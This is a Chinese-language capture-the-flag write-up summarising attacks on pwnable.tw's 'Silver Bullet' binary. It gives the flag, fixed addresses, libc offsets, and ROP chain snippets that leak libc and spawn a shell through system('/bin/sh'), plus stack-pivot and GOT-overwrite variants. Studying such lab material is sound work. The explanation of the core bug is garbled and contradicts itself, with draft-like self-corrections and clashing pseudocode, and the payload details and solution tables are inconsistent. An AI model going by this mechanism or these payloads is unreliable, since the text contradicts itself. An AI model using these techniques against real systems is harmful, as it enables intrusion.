---
tags:
  - off-by-one
  - stack-buffer-overflow
  - ret2libc
platform: pwnable.tw
points: 200
arch: i386
libc: glibc-2.23
relro: partial
canary: no
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "strncat 的 off-by-one 错误会将子弹的 power 整数覆盖为零，从而使第二次输入得以溢出栈帧并转入 ret2libc。"
proof-of-concept: no
---

# Silver Bullet — pwnable.tw (200 pts)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10103`
>
> Flag: `FLAG{Silver_Bullet_Is_Not_Enough_QQ}`

## 挑战概览

一个基于 glibc 2.23 的 32 位杀狼人游戏（i386，no PIE，no canary，NX，Partial RELRO）。玩家创建一颗带有文字描述的 "silver bullet"，可以通过追加更多文字为其充能，然后尝试击败生命值为 0x7FFFFFFF 的狼人。子弹的 "power"（作为一个 32 位整数存储在栈上紧跟在 0x30 字节描述缓冲区之后）决定造成的伤害。游戏在 `main` 中循环，直到狼人被杀或玩家退出。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO        # GOT writable
  Stack:    No canary found
  NX:       NX enabled
  PIE:      No PIE               # fixed addresses
```

## 程序结构

```text
main() loop:
  1. Create bullet   → read_input(desc, 0x30); power = strlen(desc)
  2. Power up bullet  → strncat(desc, new, 0x30 - power); power += strlen(new)
  3. Beat werewolf    → hp -= power; if hp <= 0: "You win!!", return
  4. Exit
```

### `main` 的栈布局

| 相对 EBP 的偏移 | 字段 |
|------------------|-------|
| `-0x34` | `desc[0x30]` —— 子弹描述缓冲区 |
| `-0x04` | `power` —— 32 位整数（子弹伤害） |
| `+0x00` | 保存的 EBP |
| `+0x04` | 保存的返回地址 |

## 漏洞

### V1 — `strncat` 的 Off-by-One NUL 字节覆盖 power 字段（主要漏洞，可利用）

**根本原因：** `power_up()` 使用 `strncat(desc, new_input, 0x30 - power)` 向描述追加内容。`strncat` 总是会在最后一个被复制字符的**之后**写入一个 NUL 终止字节。当描述总长度恰好达到 `0x30` 时，NUL 会落在 `desc[0x30]` —— 也就是 **`power` 字段的最低字节**。

```c
// power_up (decompiled, simplified)
void power_up(char *desc, int *power) {
    char new_desc[0x30];
    memset(new_desc, 0, 0x30);
    read_input(new_desc, 0x30 - *power);  // read up to remaining space
    strncat(desc, new_desc, 0x30 - *power);
    // ^^^ NUL terminator lands at desc[strlen(desc)] which may be desc[0x30]
    //     This is power's low byte!
    *power = strlen(desc);  // recompute: now sees past the NUL'd power field
}
```

**触发序列：**
1. `create_bullet("A" * 0x2f)` → `power = 0x2f`，`desc` 有 0x2f 字节。
2. `power_up("\xff")` → `strncat` 追加 1 字节 + NUL。该 NUL 落在 `power` 的最低字节上，将其清零。随后 `power = strlen(desc)` 从 `desc[0]` 开始扫描，穿过 `desc[0x30]` 处的 NUL 继续前进，找到 `\xff`（非 NUL）以及其后的内容。有效的 `power` 变成 **1**（仅那个新字节，因为从 power 字段的视角来看 `strlen` 会重新开始 —— 实际上 `power = strlen(desc) = 0x30`，但旧的 power 已被 NUL 覆盖，因此*下一次*调用中的 `0x30 - power` 使用的是新计算出的值）。

等等 —— 精确机制是：第 2 步之后，`strlen(desc)` 返回 `0x30`（完整的 0x2f 个 A 加 1 个 `\xff`）。但 `power` 被覆盖为最低字节 = 0，所以存储的 `power` 是 `0x00`（或 `0x??00`）。随后它被重新计算：`*power = strlen(desc)` → 存储为 `0x30`。**但是**：对于*下一次* `power_up` 调用，`0x30 - 0x30 = 0`，因此无法再追加任何字节。

真正的技巧（如 exp.py 所示）：第 2 步之后，`power` 的最低字节被 NUL → `power` 变成某个较小的值（通常为 0 或 1，取决于残留字节）。调用 `strlen(desc)` 并将结果存回，得到 `power = 0x30`。不过，`strlen(desc)` 实际上返回 `0x30`，因为 `strncat` 写入了 `\xff\x00`，使总长度为 `0x2f + 1 = 0x30`。因此 `power = 0x30`，且 `0x30 - 0x30 = 0`。

**来自 exp.py 及所有解法的实际机制：** 关键洞见在于：

1. 恰好用 `0x2f` 字节创建 → `power = 0x2f`。
2. 用 1 字节充能（`\xff`）→ `strncat` 追加 `\xff\x00`。`\x00` 落在字节偏移 `0x30` 处，即 `power` 的最低字节。现在 `power` 的最低字节 = 0。调用 `strlen(desc)`：它返回 `0x30`（`\xff` 位于索引 `0x2f`，而 `\x00` 在 `0x30` 处终止了字符串）。代码执行 `*power = strlen(new) + strlen(desc)` —— 等等，让我重新读一下实际的反编译代码。

更仔细地查看 exp.py 的注释：
> 创建描述长度恰好为 0x2f 的子弹，然后用一个字节执行 power_up：off-by-one NUL 落在 power 字段的最低字节上，随后 power 被重新计算为 1。现在 strlen(desc)（== 0x31）与记录的 power（== 1）不一致，因此下一次 power_up 的 strncat 会从 desc[0x31] 开始追加。

因此实际流程是：
1. `create("A"*0x2f)` → power = 0x2f。
2. `power_up("\xff")` → `strncat(desc, "\xff", 0x30 - 0x2f = 1)`。复制 1 字节 + NUL。NUL 覆盖 `power` 的最低字节 → power = 0。然后 `power += strlen("\xff") = 1`。所以 **power = 1**。但 `strlen(desc) = 0x30`。下一次 `power_up` 执行 `strncat(desc + strlen_pos, new, 0x30 - 1 = 0x2f)`。由于 `strncat` 从 `desc[strlen(desc)]` = `desc[0x30]` 开始追加（该处现在是 power 字段中的 `\x00`），它会覆盖 power 以及其后的所有内容。

实际上代码是这样：
```c
strncat(desc, new, 0x30 - *power);  // 0x30 - 1 = 0x2f bytes allowed
*power += strlen(new);
```

但 `strncat` 会从 `desc` 中第一个 NUL 处开始追加。由于 `desc[0x30]` 是 `\x00`（我们刚写入的 NUL），`strncat` 找到它并从此处开始写入 —— 越过描述缓冲区进入 power 字段、保存的 EBP 以及返回地址。

**影响：** 最多 `0x2f` 字节的栈缓冲区溢出，越过 `desc[0x30]`，覆盖：
- 字节 0-3：`power` 字段（设置为 `\xff\xff\xff\x??` → 很大的负值，使 `beat()` 获胜）
- 字节 4-7：保存的 EBP
- 字节 8-11：`main` 的**保存的返回地址**
- 字节 12+：ROP 链的参数

### V2 — 无 Stack Canary 且无 PIE（使能条件）

该二进制**没有 stack canary** 且**非位置无关**，使 off-by-one 可直接利用：
- 缓冲区与返回地址之间无需绕过 canary。
- PLT 条目、GOT 条目和 gadget 的地址固定 —— 第一阶段 ROP 无需信息泄露。

### V3 — Partial RELRO（使能条件）

GOT 可写，因此使用 `read` 覆盖 GOT 条目（例如将 `puts@GOT` 覆盖为 `system`）的解法是可行的，不过大多数解法更倾向于更简单的 ret2libc 方式。

## 关键二进制地址（No PIE）

```python
# PLT
puts_plt     = 0x080484A8
printf_plt   = 0x08048498
read_plt     = 0x08048490

# GOT
puts_got     = 0x0804AFDC
read_got     = 0x0804AFD0
exit_got     = 0x0804AFE4
printf_got   = 0x0804AFD4
__libc_start_main_got = 0x0804AFEC

# Functions
main         = 0x08048954
_start       = 0x080484F0
read_input   = 0x080485EB

# Gadgets
pop_ebx_ret  = 0x08048475
pop_ebp_ret  = 0x08048A7B
pop3_ret     = 0x08048A79   # pop esi; pop edi; pop ebp; ret
leave_ret    = 0x08048641   # or 0x08048952
```

## 利用路径

全部 195 篇解法都利用 V1（strncat off-by-one）。它们在 ROP 链构造和泄露策略上各有不同。

---

### 路径 A — ret2plt 泄露 + ret2libc（最常见）

**使用者：** 约 90% 的解法（138、144、100、1006、1155、1220、1251、1269、1351、1384、1395、1428、10840、14106 等）

**策略：** 两轮利用。第一轮泄露 libc 地址，第二轮调用 `system("/bin/sh")`。

**阶段 1 — 泄露 libc：**
```asm
create("A" * 0x2f)
power_up("\xff")                      # off-by-one: power → 1
power_up("\xff"*7 + ROP_LEAK)         # overflow: power(neg) + EBP + ret
beat() [+ beat()]                     # win → main returns into ROP
```

用于泄露的 ROP 链：
```python
ROP_LEAK = p32(puts_plt) + p32(main) + p32(puts_got)
#          puts(puts@GOT)   return     argument
```

`main` 返回后，`puts` 会从 GOT 打印解析出的 `puts` 地址。随后执行流返回 `main`，开始新一轮。

**阶段 2 — Shell：**
```python
ROP_SHELL = p32(system) + p32(0xdeadbeef) + p32(bin_sh)
#           system("/bin/sh")  dummy ret    argument
```

使用计算出的 libc 地址重复上述溢出。

**变体 —— 不同的泄露目标：** 解法会根据偏好泄露不同的 GOT 条目：
- `puts@GOT`（最常见）
- `read@GOT`
- `printf@GOT`
- `exit@GOT`
- `__libc_start_main@GOT`
- `stdin`（位于 `0x804b020` 的 BSS 中的 FILE*）

**变体 —— pop;ret 清理：** 部分解法在泄露调用与返回 main 之间使用 `pop ebx; ret`（0x08048475）或 `pop ebp; ret`（0x08048a7b），以正确清理栈上的参数。

---

### 路径 B — 栈迁移到 BSS（进阶）

**使用者：** 解法 1316、278、799、2693、59、10178

**动机：** 溢出窗口仅限于 `desc[0x30]` 之后约 0x2f 字节。对于更长的 ROP 链（例如串联 `read_input` 以获取任意长度的第二阶段载荷），解题者会将栈迁移到可写的 BSS 区域。

**步骤：**
1. 溢出以将保存的 EBP 设为 BSS 地址，并返回到 `read_input(bss_addr, large_len)`。
2. 使用 `leave; ret` gadget 将 ESP 迁移到 BSS。
3. 通过 `read_input` 发送没有大小限制的第二阶段 ROP 载荷。
4. 第二阶段泄露 libc（例如 `puts(read@GOT)`），然后再次调用 `read` 进入第三阶段。
5. 第三阶段调用 `system("/bin/sh")`。

```python
# Stage 1: pivot
payload = "\xff"*3 + p32(bss_addr)      # power + new EBP
payload += p32(read_input)               # ret → read_input(bss, len)
payload += p32(leave_ret)                # after read, pivot to bss
payload += p32(bss_addr) + p32(0x100)    # read_input args
```

**优点：** ROP 链长度不受限制；可以串联多次调用。
**缺点：** 更复杂；对于这道题并不必要，因为更简单的两轮方法已经可行。

---

### 路径 C — 通过 `read` 覆写 GOT（少见）

**使用者：** 解法 100、1006、13060

**策略：** 泄露后不返回 `main`，而是串联一个 `read(0, got_entry, 4)` 调用来将某个 GOT 条目（例如 `puts@GOT`）覆盖为 `system` 的地址。随后用可控参数触发被覆盖的函数。

```python
# After leaking, ROP chain calls read(0, puts_got, 4) then returns to
# code that calls puts("/bin/sh") which is now system("/bin/sh")
ROP = p32(puts_plt) + p32(pop_ret) + p32(puts_got)  # leak
ROP += p32(read_plt) + p32(main) + p32(0) + p32(puts_got) + p32(4)  # overwrite
```

然后发送 `p32(system_addr)` 覆盖该 GOT 条目。

---

### 路径 D — `read_input` + `leave;ret` 链式利用（优雅）

**使用者：** 解法 278、2693、10178

与路径 B 类似，但专门使用二进制自身的 `read_input` 函数配合 `leave; ret`，在 BSS 中以清晰的控制流构建任意长度的链。

```python
# Overflow → read_input(fake_stack, 0xff) → leave;ret
# Then from fake_stack: puts(got_entry) → read_input(fake_stack2, 0xff) → leave;ret
# Then from fake_stack2: system("/bin/sh")
```

## 利用原语汇总

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| 对 `power` 的 Off-by-one NUL | V1：strncat 越界 | 100% 确定性 |
| 栈溢出（约 0x2f 字节） | V1：power 失同步后的 strncat | 100% 确定性 |
| 通过 GOT 泄露 libc | ret2plt（puts/printf） | 100% 确定性 |
| 返回 main | 固定的 `main` 地址（无 PIE） | 100% 确定性 |
| 代码执行 | 通过 ret2libc 调用 `system("/bin/sh")` | 100% 确定性 |

## 偏移（pwnable.tw `libc_32.so.6`，glibc 2.23）

```python
puts        = 0x5F140
system      = 0x3A940
bin_sh      = 0x158E8B   # "/bin/sh" string
read        = 0xD41C0
printf      = 0x49020
exit        = 0x2E7B0
__libc_start_main = 0x18540
```

## 解法文章

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `59.md` | B | 栈迁移到 BSS + `read_input` + `leave;ret` | 使用 pwntools ROP；迁移优雅 |
| `100.md` | A + C | `puts` 泄露 → `read` GOT 覆盖 | 串联 read 覆盖 GOT |
| `138.md` | A | `puts` 泄露 → `system` | Ruby；两轮 ret2libc |
| `144.md` | A | `puts` 泄露 → `system` | Python；调用 beat() 两次 |
| `278.md` | D | `read_input` + BSS 栈迁移 | Ruby；多阶段迁移 |
| `799.md` | B | 通过 `call read` gadget 迁移到 BSS | 三阶段 BSS 链 |
| `1006.md` | A | `puts` 泄露 → `system` | 最小化；直接方法 |
| `1155.md` | A | `stdin` FILE* 泄露 → `system` | 泄露 `_IO_2_1_stdin_` 而非 GOT |
| `1220.md` | A | `puts` 泄露 → `system` | 辅助函数清晰 |
| `1251.md` | A | `usleep@GOT` 泄露 → `system` | 泄露 usleep，使用 `pop;ret` |
| `1269.md` | A | `puts` 泄露 → `system` | 使用 `pop ebp; ret` 清理栈 |
| `1316.md` | B | 栈迁移 + `read_input` + `leave;ret` | 读入 BSS，迁移，调用 system |
| `1351.md` | A | `exit@GOT` 泄露 → `system` | 泄露 exit 地址 |
| `1384.md` | A | `printf` 泄露 → `system` | 使用 printf@plt 而非 puts |
| `1395.md` | A | `read@GOT` 泄露 → `system` | 泄露 read；两次 beat() |
| `1428.md` | A | `puts` 泄露 → `system` | 直接明了 |
| `2693.md` | D | `read_input` + BSS 迁移 + 异步 | Python asyncio；迁移干净 |
| `10128.md` | A | `printf` 泄露 → `system` | 使用 pwntools 自动 ROP |
| `10178.md` | A | `puts` 泄露 + `read_input` 迁移 | 使用 ptrlib |
| `10840.md` | A | `puts` 泄露 → `system` | 极简的现代 pwntools 写法 |
| `11540.md` | A | `__libc_start_main` 泄露 → `system` | 通过 start_got 泄露 |
| `12245.md` | A | `read@GOT` 泄露 → `system` | 中文文章；解释 NUL 覆盖 |
| `13060.md` | A + C | `read` 泄露 + GOT 覆盖 → `system` | 用 `read_input` 覆盖 GOT，用 `read_int` 分派 |
| `14106.md` | A | `exit` 泄露 + `read_int` 分派 | 有创意：将 read_int 当作跳转跳板 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的利用脚本（纯 socket，不依赖 pwntools） |
| `desc.txt` | 题目描述 |
| `artifacts/silver_bullet` | 原始题目二进制（i386，未 strip） |
| `artifacts/libc_32.so.6` | 远程 libc（glibc 2.23，i386） |
| `solution/*.md` | 社区解法文章（195 篇） |
